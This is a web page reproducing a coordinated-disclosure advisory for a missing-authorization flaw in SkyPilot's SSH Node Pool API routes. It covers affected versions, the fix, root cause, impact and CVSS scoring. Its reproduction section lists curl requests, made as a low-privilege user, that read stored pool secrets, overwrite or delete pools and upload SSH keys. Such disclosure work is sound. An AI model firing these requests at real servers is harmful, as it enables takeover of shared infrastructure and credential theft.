---
title: "GHSA-jm7x-wgc3-gfv3"
heading: "GHSA-jm7x-wgc3-gfv3"
role: "Missing authorization on SSH Node Pool routes lets non-admin users modify, delete, deploy and tear down shared node pools"
seo_title: "GHSA-jm7x-wgc3-gfv3: Missing authorization on SSH Node Pool routes lets non-admin users modify… - Sanaan Fayaz Wani"
ghsa_id: "GHSA-jm7x-wgc3-gfv3"
cve_id: ""
published_at: "2026-12-21"
permalink: /advisories/ghsa-jm7x-wgc3-gfv3/
layout: c2
description: "Missing authorization on SSH Node Pool routes lets non-admin users modify, delete, deploy and tear down shared node pools. skypilot, CVSS 8.8 High, CWE-862 Missing authorization. Writeup by Sanaan Fayaz Wani, the credited reporter."
image: /assets/img/og/ghsa-jm7x-wgc3-gfv3.png
kicker_repo: "skypilot-org/skypilot"
comments: false
last_modified_at: 2026-12-22T19:55:01+00:00
---
<section class="sec g" id="writeup" aria-labelledby="h-writeup" data-sev="high" data-score="8.8" data-sevword="High" data-short="Fix differs by range">
  <h2 id="h-writeup" class="vh">GHSA-jm7x-wgc3-gfv3</h2>
  <div class="ah" data-sev="high"><div class="ah-score"><p class="ah-num">8.8</p><p class="ah-sev">High</p><p class="ah-of">CVSS 3.1 base</p><div class="ah-meter" aria-hidden="true"><i style="width:88%"></i></div><ol class="tlv" aria-label="Disclosure timeline"><li><b>2026-10-22</b><span>Reported privately</span></li><li><span class="tlv-d">60 days later</span><b>2026-12-21</b><span>Published by the maintainer</span></li></ol></div><div class="act"><p class="act-k">What to do</p><p class="act-v multi">If you run <b>skypilot</b> <b>0.10.0 to before 0.14.2</b>, upgrade to <b>0.14.2</b> or later.<br>If you run <b>skypilot-nightly</b> <b>before 1.0.0.dev20261028</b>, upgrade to <b>1.0.0.dev20261028</b> or later.</p></div><p class="ts"><em>Anyone who can reach it over the network</em>, with <em>a low-privilege account</em> and no user interaction, can <em>read and change sensitive data and make it unavailable</em>.<span class="ts-src">Read from the CVSS 3.1 vector</span></p><div class="bx" style="--n:4"><div class="bx-head"><span class="k-lab">CVSS 3.1 metrics</span></div><div class="bx-row"><p class="bx-g">To exploit it</p><dl class="bx-grid"><div class="bx-c"><dt>Attack vector</dt><dd>Network</dd></div><div class="bx-c"><dt>Attack complexity</dt><dd>Low</dd></div><div class="bx-c"><dt>Privileges required</dt><dd>Low</dd></div><div class="bx-c"><dt>User interaction</dt><dd>None</dd></div></dl></div><div class="bx-row"><p class="bx-g">What it gets</p><dl class="bx-grid"><div class="bx-c"><dt>Confidentiality</dt><dd>High</dd></div><div class="bx-c"><dt>Integrity</dt><dd>High</dd></div><div class="bx-c"><dt>Availability</dt><dd>High</dd></div><div class="bx-c"><dt>Scope</dt><dd>Unchanged</dd></div></dl></div><p class="bx-foot"><a href="https://www.first.org/cvss/calculator/3.1#CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H" rel="noopener">Open this vector in the FIRST calculator &#8599;</a></p></div><dl class="meta"><div class="meta-i wide"><dt class="k-lab">Weakness</dt><dd class="meta-v"><abbr title="Missing Authorization">CWE-862</abbr> <span class="meta-s">Missing Authorization</span></dd></div><div class="meta-i"><dt class="k-lab">Advisory</dt><dd class="meta-v"><a href="https://github.com/skypilot-org/skypilot/security/advisories/GHSA-jm7x-wgc3-gfv3">GHSA-jm7x-wgc3-gfv3</a></dd></div><div class="meta-i"><dt class="k-lab">CVE</dt><dd class="meta-v">not assigned</dd></div><div class="meta-i"><dt class="k-lab">Vector</dt><dd class="meta-v"><span class="vec">CVSS:3.1/<wbr>AV:N/<wbr>AC:L/<wbr>PR:L/<wbr>UI:N/<wbr>S:U/<wbr>C:H/<wbr>I:H/<wbr>A:H</span></dd></div><div class="meta-i wide"><dt class="k-lab">Also in skypilot</dt><dd class="meta-v"><a href="/advisories/ghsa-wvhh-j8v9-82p8/">GHSA-wvhh-j8v9-82p8</a> 8.3 · <a href="/advisories/ghsa-pc25-mw6j-g6gg/">GHSA-pc25-mw6j-g6gg</a> 8.8 · <a href="/advisories/ghsa-v39p-35qf-mwm4/">GHSA-v39p-35qf-mwm4</a> 8.8 · <a href="/advisories/ghsa-gp9p-w5q7-vx83/">GHSA-gp9p-w5q7-vx83</a> 6.5 · <a href="/advisories/ghsa-x8p8-gv9p-p4mw/">GHSA-x8p8-gv9p-p4mw</a> 8.8</dd></div></dl><div class="tl" role="group" aria-label="Disclosure timeline"><div class="tl-n"><b>2026-10-22</b><span>Reported privately</span></div><div class="tl-seg"><span>60 days</span></div><div class="tl-n"><b>2026-12-21</b><span>Published by the maintainer</span></div></div><p class="ah-note">This page reproduces the published advisory for this finding. The advisory of record is linked above.</p></div>
  <div class="col-body prose" markdown="1">

### Affected versions

<div class="vts"><div class="vt" aria-hidden="true"><div class="vt-pkg">skypilot<span class="k-lab">pip</span></div><div class="vt-bar"><div class="vt-pre">Not listed as affected</div><div class="vt-bad"><b>0.10.0</b><i>Affected</i><b>before 0.14.2</b></div><div class="vt-fix">Fixed in <b>0.14.2</b></div></div></div><div class="vt" aria-hidden="true"><div class="vt-pkg">skypilot-nightly<span class="k-lab">pip</span></div><div class="vt-bar nolo"><div class="vt-bad"><b>No lower bound</b><i>Affected</i><b>before 1.0.0.dev20261028</b></div><div class="vt-fix">Fixed in <b>1.0.0.dev20261028</b></div></div></div></div>

| Package | Ecosystem | Vulnerable | Fixed in |
|:--|:--|:--|:--|
| `skypilot` | pip | >= 0.10.0, < 0.14.2 | 0.14.2 |
| `skypilot-nightly` | pip | < 1.0.0.dev20261028 | 1.0.0.dev20261028 |
{: .vh}

## Summary
The `/ssh_node_pools/*` routes manage a global, non-workspace-scoped resource: the SSH Node Pool registry, its stored SSH keys, and the deploy/teardown of k3s on the managed on-prem/BYO nodes. None of these routes appear in the default `user`-role RBAC blocklist, and the role uses blocklist (default-allow) semantics. As a result, any authenticated lowest-privilege `user`-role account can read, overwrite and delete the server-wide pool config, upload SSH key files, and trigger the API server to SSH into pool hosts to run or tear down k3s. The update path stores the submitted config without validation.

## Patches
Fixed in 0.14.2. All SSH Node Pool write and key routes are admin-only, and reads by non-admins have credentials redacted.

## Affected
Versions `>= 0.10.0, < 0.14.2`. Fixed in 0.14.2. `sky/users/rbac.py`, `sky/ssh_node_pools/server.py`, `sky/ssh_node_pools/core.py`.

## Steps to Reproduce

### Setup
```
docker run -d --name sky --user root -p 127.0.0.1:46580:46580 <image> \
  sh -c 'exec sky api start --deploy --enable-basic-auth --host 0.0.0.0 --foreground'
curl -su skypilot:skypilot -X POST http://127.0.0.1:46580/users/create \
  -H 'Content-Type: application/json' -d '{"username":"mallory","password":"mallorypass","role":"user"}'
```
As admin, create a pool config that contains a sudo/SSH password and an identity_file path.

### Attack (as mallory, role=user)
```
# read the global pool config (incl. secrets):
curl -su mallory:mallorypass http://127.0.0.1:46580/ssh_node_pools
# overwrite it:
curl -su mallory:mallorypass -X POST http://127.0.0.1:46580/ssh_node_pools -H 'Content-Type: application/json' -d '<attacker pool config>'
# upload an SSH key, and delete a pool:
curl -su mallory:mallorypass -X POST http://127.0.0.1:46580/ssh_node_pools/keys -d '<key>'
curl -su mallory:mallorypass -X DELETE http://127.0.0.1:46580/ssh_node_pools/<name>
```

### Observed (captured)
All four operations returned 200 and the changes landed (overwrite replaced the pool with attacker values; delete left `{}`). Negative control: the same token on the blocklisted `/users/create` returned 403, confirming RBAC is enforcing and these routes are simply absent from the blocklist.

## Root cause
`sky/users/rbac.py`, `_DEFAULT_USER_BLOCKLIST` (lines 15 to 55) contains only workspace/user CUD and debug-dump entries; no `/ssh_node_pools*` entry exists. The role is evaluated with blocklist semantics (`sky/users/permission.py`), so any unlisted route is allowed. The router mounts at the top-level `/ssh_node_pools` prefix (`sky/server/server.py:1419`), outside the `/api/` and `/dashboard/` short-circuit, so the RBAC middleware runs and the blocklist is the only gate. `sky/ssh_node_pools/core.py:46` `update_pools` stores the submitted dict without calling `_validate_pool_config` (validation lives only in the unused `add_or_update_pool`). Deploy/down (`core.ssh_up` to `sky/ssh_node_pools/deploy/deploy.py`) is scheduled with only `auth_user`, no ownership or admin gate.

## Impact
Any authenticated low-privilege user can take over, destroy or redeploy the organization's shared SSH-managed Kubernetes infrastructure. Deleting a pool config is not auto-recoverable (an admin must restore from an external backup). Triggering deploy/down makes the server SSH into separately administered hosts with server-held credentials and uninstall or reinstall k3s on them.

## Suggested fix
Add every `/ssh_node_pools*` route (GET, POST, the key routes, deploy, down, DELETE) to the admin-only set, i.e. to `_DEFAULT_USER_BLOCKLIST` (or require the admin role on the router). Call `_validate_pool_config` on the update path. Redact secret fields from any read response (see GHSA-gp9p-w5q7-vx83).

## CVSS and CWE
Confident, fully live-proven (control-plane CRUD, key upload, config/credential disclosure, config delete): `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = 8.8 High.
Arguable ceiling if the server-driven k3s teardown of the separately administered pool hosts is credited as a cross-authority effect (code-reachable, not live-fired here): `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:C/C:H/I:H/A:H` = 9.9.
Maintainer assessment: `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H` = 8.8 High. Scope is Unchanged: the API server is already authorized to use its cloud and Kubernetes credentials, so taking it over does not cross into another authority (CVSS 3.1 User Guide, section 3.5, example 10).
CWE-862 (Missing Authorization).

<section class="fs-inline" aria-labelledby="h-record"><h2 id="h-record" class="no-idx">The record</h2><dl class="fs"><dt>Weakness</dt><dd><b>CWE-862</b> Missing Authorization</dd><dt>Affected</dt><dd><span class="fs-v">skypilot <b>0.10.0 to before 0.14.2</b><span class="fs-gap">fixed in 0.14.2</span></span><span class="fs-v">skypilot-nightly <b>before 1.0.0.dev20261028</b><span class="fs-gap">fixed in 1.0.0.dev20261028</span></span></dd><dt>Disclosure</dt><dd><b>2026-10-22</b> Reported privately<br><span class="fs-gap">60 days later</span><b>2026-12-21</b> Published</dd><dt>Advisory</dt><dd><a href="https://github.com/skypilot-org/skypilot/security/advisories/GHSA-jm7x-wgc3-gfv3">GHSA-jm7x-wgc3-gfv3</a></dd><dt>Also in skypilot</dt><dd><a href="/advisories/ghsa-wvhh-j8v9-82p8/">GHSA-wvhh-j8v9-82p8</a> 8.3<br><a href="/advisories/ghsa-pc25-mw6j-g6gg/">GHSA-pc25-mw6j-g6gg</a> 8.8<br><a href="/advisories/ghsa-v39p-35qf-mwm4/">GHSA-v39p-35qf-mwm4</a> 8.8<br><a href="/advisories/ghsa-gp9p-w5q7-vx83/">GHSA-gp9p-w5q7-vx83</a> 6.5<br><a href="/advisories/ghsa-x8p8-gv9p-p4mw/">GHSA-x8p8-gv9p-p4mw</a> 8.8</dd></dl></section>

## About this writeup

Sanaan Fayaz Wani (GitHub [`sfwani`](https://github.com/sfwani)) reported this vulnerability to the `skypilot` maintainers under coordinated disclosure and is credited as a reporter in [GHSA-jm7x-wgc3-gfv3](https://github.com/skypilot-org/skypilot/security/advisories/GHSA-jm7x-wgc3-gfv3), published 2026-12-21.

All published findings: [advisory index](/advisories/).


  </div>
  <aside class="srail" aria-label="Fact sheet" data-sev="high"><div class="sr-h"><span class="sr-num">8.8</span><span class="sr-sev">High</span></div><p class="sr-src">CVSS 3.1 base</p><dl class="fs"><dt>Weakness</dt><dd><b>CWE-862</b> Missing Authorization</dd><dt>Affected</dt><dd><span class="fs-v">skypilot <b>0.10.0 to before 0.14.2</b><span class="fs-gap">fixed in 0.14.2</span></span><span class="fs-v">skypilot-nightly <b>before 1.0.0.dev20261028</b><span class="fs-gap">fixed in 1.0.0.dev20261028</span></span></dd><dt>Disclosure</dt><dd><b>2026-10-22</b> Reported privately<br><span class="fs-gap">60 days later</span><b>2026-12-21</b> Published</dd><dt>Advisory</dt><dd><a href="https://github.com/skypilot-org/skypilot/security/advisories/GHSA-jm7x-wgc3-gfv3">GHSA-jm7x-wgc3-gfv3</a></dd><dt>Also in skypilot</dt><dd><a href="/advisories/ghsa-wvhh-j8v9-82p8/">GHSA-wvhh-j8v9-82p8</a> 8.3<br><a href="/advisories/ghsa-pc25-mw6j-g6gg/">GHSA-pc25-mw6j-g6gg</a> 8.8<br><a href="/advisories/ghsa-v39p-35qf-mwm4/">GHSA-v39p-35qf-mwm4</a> 8.8<br><a href="/advisories/ghsa-gp9p-w5q7-vx83/">GHSA-gp9p-w5q7-vx83</a> 6.5<br><a href="/advisories/ghsa-x8p8-gv9p-p4mw/">GHSA-x8p8-gv9p-p4mw</a> 8.8</dd></dl><a class="sr-top" href="#top">Back to top</a></aside>
</section>
